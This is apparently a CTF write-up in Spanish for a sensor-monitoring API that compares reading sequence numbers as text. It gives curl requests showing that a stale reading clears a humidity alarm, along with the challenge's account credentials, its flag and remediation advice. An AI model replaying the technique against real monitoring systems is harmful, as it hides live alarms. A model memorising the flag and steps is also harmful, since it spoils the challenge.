# Alarmas de conservación: Vértice Sensores

**Resumen**

La API de Vértice Sensores compara la `secuencia` de las lecturas como **texto** (orden lexicográfico) en lugar de como número. El contrato define `secuencia` como texto decimal de 1 a 12 cifras sin ceros a la izquierda (`^[1-9][0-9]{0,11}$`) y promete que una lectura solo reemplaza a la vigente si su secuencia es **posterior**; así, una lectura vieja nunca debería borrar una alarma más reciente. En la copia del banco de pruebas, con el sensor `VS-D2-HR01` en alarma (`humedad_alta`, vigente `4127`), envié una lectura normal con secuencia `"999"`: numéricamente 999 < 4127, pero como texto `"999" > "4127"` (el primer carácter `'9'` es mayor que `'4'`). La API respondió **201**, la marcó como `aplicada`, la dejó como vigente y cerró la alarma, abriendo el parte de incidencia `PI-D2-0002` con verificación `cierre_con_lectura_anterior` y la marca `VDP{lote6_a12_c7sk9p271kx0u1}`.

**Pasos para reproducir**

Base: `https://c1530d183500.vpd.do` (copia del banco de pruebas de Vértice Sensores). Cuenta de simulación autorizada: `simulador.d2` / `Vertice-D2-Sim-2027` (solo sensor `VS-D2-HR01`). El sensor tiene umbrales de humedad 45.0–60.0 % y temperatura 16.0–21.0 °C.

1. Pedir token:

   ```sh
   curl -sS -X POST "$BASE/v1/sesion" -H 'Content-Type: application/json' \
     -d '{"usuario":"simulador.d2","clave":"Vertice-D2-Sim-2027"}'
   ```

   Respuesta: `{"token":"<token>","tipo":"Bearer","expira_en_segundos":7200,...}`. Las llamadas siguientes envían `Authorization: Bearer <token>`.

2. Estado inicial del sensor (`GET /v1/sensores/VS-D2-HR01`, sin token):

   ```json
   {
     "id": "VS-D2-HR01",
     "estado": "alarma",
     "alarma": {"motivo": "humedad_alta", "abierta_en_secuencia": "4124"},
     "vigente": {"secuencia": "4127", "llegada": 27, "temperatura": "19.4", "humedad_relativa": "68.4"}
   }
   ```

   La humedad vigente (68.4 %) supera el máximo de 60.0 %; la alarma está abierta desde la secuencia 4124. El historial (`GET /v1/sensores/VS-D2-HR01/lecturas`, con token) muestra las lecturas aplicadas 4125–4127 y la incidencia previa `PI-D2-0001` (`cerrada_por: "4109"`).

3. Enviar una lectura **anterior** en valor, pero con menos cifras, que vuelve al rango normal:

   ```sh
   curl -sS -i -X POST "$BASE/v1/sensores/VS-D2-HR01/lecturas" \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"secuencia":"999","temperatura":"19.4","humedad_relativa":"56.0"}'
   ```

   Respuesta **HTTP/2 201**:

   ```json
   {"lectura":{"llegada":28,"secuencia":"999","temperatura":"19.4","humedad_relativa":"56.0","estado":"normal","motivo":null,"resultado":"aplicada","rechazo":null,"registrada_por":"simulador.d2"},
    "sensor":{"id":"VS-D2-HR01","estado":"normal","alarma":null,
      "vigente":{"secuencia":"999","llegada":28,"temperatura":"19.4","humedad_relativa":"56.0"}},
    "incidencia":{"numero":2,"codigo":"PI-D2-0002","parte":"/v1/sensores/VS-D2-HR01/incidencias/2"}}
   ```

   La lectura `"999"` es válida según el contrato (`^[1-9][0-9]{0,11}$`), pero numéricamente 999 < 4127: es anterior a la lectura en alarma 4127 y a la lectura 4125/4126. Aun así la API la aceptó como posterior, cambió el estado de `alarma` a `normal`, borró `alarma: null` y abrió un parte de incidencia.

4. Confirmar el estado público tras el envío (`GET /v1/sensores/VS-D2-HR01`):

   ```json
   {"id":"VS-D2-HR01","estado":"normal","alarma":null,
    "vigente":{"secuencia":"999","llegada":28,"temperatura":"19.4","humedad_relativa":"56.0"}}
   ```

5. Leer el parte de incidencia abierto (`GET /v1/sensores/VS-D2-HR01/incidencias/2` con token):

   ```json
   {"parte":{
     "codigo":"PI-D2-0002","numero":2,
     "alarma":{"motivo":"humedad_alta","abierta_en_secuencia":"4124",
       "ultima_lectura_en_alarma":{"llegada":27,"secuencia":"4127","temperatura":"19.4","humedad_relativa":"68.4","estado":"alarma","resultado":"aplicada"}},
     "cierre":{"llegada":28,"secuencia":"999","temperatura":"19.4","humedad_relativa":"56.0","estado":"normal","resultado":"aplicada"},
     "verificacion":{"resultado":"cierre_con_lectura_anterior",
       "detalle":"La lectura que cerró la alarma (secuencia 999) es anterior a la última lectura en alarma (secuencia 4127): un dato viejo dejó el sensor en «normal» mientras la alarma seguía vigente.",
       "sello":"VDP{lote6_a12_c7sk9p271kx0u1}"},
     "seguimiento":"Revisar el depósito D-2: la última lectura en alarma (68.4 %) estaba fuera del límite (60.0 %) ..."}
   }
   ```

   La propia API emite la marca `VDP{lote6_a12_c7sk9p271kx0u1}` en la verificación del parte, confirmando la ruptura de la regla «Una lectura vieja nunca puede borrar una alarma más reciente».

6. Control negativo para acotar la causa: enviar una secuencia anterior de la **misma longitud** que la vigente, `"998"`, con lectura normal:

   ```sh
   curl -sS -i -X POST "$BASE/v1/sensores/VS-D2-HR01/lecturas" \
     -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"secuencia":"998","temperatura":"19.4","humedad_relativa":"56.0"}'
   ```

   Respuesta **HTTP/2 409**:

   ```json
   {"error":{"code":409,"codigo":"secuencia_anterior","titulo":"Conflicto",
     "detalle":"La secuencia 998 no es posterior a la vigente (999): la lectura quedó en el historial como descartada y el estado del sensor no cambió.",
     "campos":{"secuencia":"tiene que ser posterior a 999"}}}
   ```

   El estado sigue en `vigente.secuencia = "999"`, `estado = "normal"`. Es decir, con igual número de cifras la comparación coincide con el orden numérico (`"998" < "999"`), pero al cambiar el número de cifras se compara como cadena: `"999" > "4127"` aunque 999 < 4127. Eso descarta que sea un problema de validación del formato y apunta directamente a una comparación lexicográfica de la secuencia.

7. Alcance y límites: la prueba se hizo solo contra la copia del grupo `https://c1530d183500.vpd.do` con la cuenta de simulación autorizada `simulador.d2` y su único sensor `VS-D2-HR01`; no se tocaron otros sensores, cuentas de simulación, infraestructura ni copias de otros grupos. Los datos son sintéticos. La respuesta `201` y el parte `PI-D2-0002` quedan como evidencia reproducible (la copia se reinicia apagando y prendiendo la máquina).

**Impacto**

La regla de negocio del equipo de conservación se rompe: una lectura vieja puede borrar una alarma más reciente. En el caso reproducido, el sensor `VS-D2-HR01` estaba en alarma por humedad alta (68.4 % frente a un máximo de 60.0 %) y una lectura anterior con secuencia `"999"` lo dejó en `normal` y cerró la alarma. El tablero público y la API muestran el depósito como normal; el equipo de conservación no programa la revisión ni el ajuste del clima mientras la alarma figure cerrada, con riesgo para textiles y papel. Además, el parte de incidencia queda con una verificación de cierre inválida (`cierre_con_lectura_anterior`) y la cronología del historial deja de ser fiable. En producción, cualquier gateway que reenvíe lecturas atrasadas de la cola después de reconectarse puede, si su número de cifras difiere del contador vigente (por ejemplo, secuencias cortas antiguas como `999` frente a `4127`, o al cambiar de 4 a 5 cifras), pisar el estado más reciente: falsos cierres de alarma, falsas aperturas si la lectura vieja está fuera de umbral, y rechazo de lecturas legítimas en sentido inverso si la comparación lexicográfica se aplica a secuencias de distinta longitud. El impacto es sobre la integridad del monitoreo y la toma de decisiones de conservación, no sobre confidencialidad ni disponibilidad.

**Remediación sugerida**

1. Comparar `secuencia` como entero de 64 bits, no como cadena: mantener en el estado la secuencia vigente como entero y convertir la `secuencia` recibida con un parser decimal estricto (el contrato ya exige `^[1-9][0-9]{0,11}$`; 12 cifras caben en un `int64`/`uint64` sin pérdida; usar `int` de Python en backend o `BigInt`/`uint64` en otros lenguajes, nunca `Number`/double). Aplicar solo si `nueva_secuencia > vigente_secuencia`; si es igual devolver `secuencia_repetida` y si es menor `secuencia_anterior` (409) con el estado intacto, tal como documenta el OpenAPI. Mantener la representación en texto solo en el JSON de entrada/salida.
2. Añadir pruebas de regresión que cubran explícitamente el cambio de longitud de cifras: vigente `4127` + nueva `"999"` → 409 `secuencia_anterior` y estado/alarma sin cambios; vigente `"999"` + nueva `"1000"` → 201 aplicada; vigente `"999"` + `"998"` → 409; iguales → `secuencia_repetida`; límites de 1, 4, 5 y 12 cifras (`999999999999`), ceros a la izquierda rechazados (422); y una prueba de invariante de que ningún cierre de incidencia puede tener `secuencia` numéricamente menor que la última lectura en alarma (lo que hoy detecta el campo `verificacion.resultado = cierre_con_lectura_anterior`). Añadir también una prueba de concurrencia/transacción para que la comprobación de secuencia y la actualización de estado/alarma/incidencia sean atómicas (evitar carreras entre dos envíos simultáneos).
3. Corregir los datos del banco de pruebas tras el despliegue: reiniciar la copia borra el estado, pero en producción sería necesario restaurar la alarma y anular/marcar la incidencia `PI-D2-0002` generada por la lectura anterior, ya que el seguimiento indica revisar el depósito D-2. Validar con una prueba automática que el tablero y `GET /v1/sensores` muestren la alarma vigente y que un reenvío atrasado del gateway no la oculte.
4. Revisar el contrato y las respuestas de error: el `detalle` de 409 ya habla correctamente de «posterior a la vigente»; conviene asegurar que los ejemplos y validaciones de `openapi.yaml` y el código compartan la misma regla numérica y añadir en la consola/tablero una indicación de la secuencia vigente para facilitar la verificación.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 40, «Alarmas de conservación: Vértice Sensores»; `a12-jugador.zip` (`LEEME.md`, `openapi.yaml`, `coleccion.postman.json`).
- Evidencia de la copia `https://c1530d183500.vpd.do`: `GET /v1/sensores/VS-D2-HR01` antes y después del envío; `POST /v1/sensores/VS-D2-HR01/lecturas` con códigos 201 (`secuencia` `"999"`) y 409 (`secuencia` `"998"`); `GET /v1/sensores/VS-D2-HR01/incidencias/2` (parte `PI-D2-0002`, `verificacion.resultado: "cierre_con_lectura_anterior"`, sello `VDP{lote6_a12_c7sk9p271kx0u1}`). El contrato `openapi.yaml` define `LecturaNueva.secuencia` con pattern `^[1-9][0-9]{0,11}$` (líneas ~1713-1745) y el 409 con `secuencia_anterior`/`secuencia_repetida` (líneas ~1006-1046).
- CWE-697 Incorrect Comparison: https://cwe.mitre.org/data/definitions/697.html ; CWE-20 Improper Input Validation: https://cwe.mitre.org/data/definitions/20.html
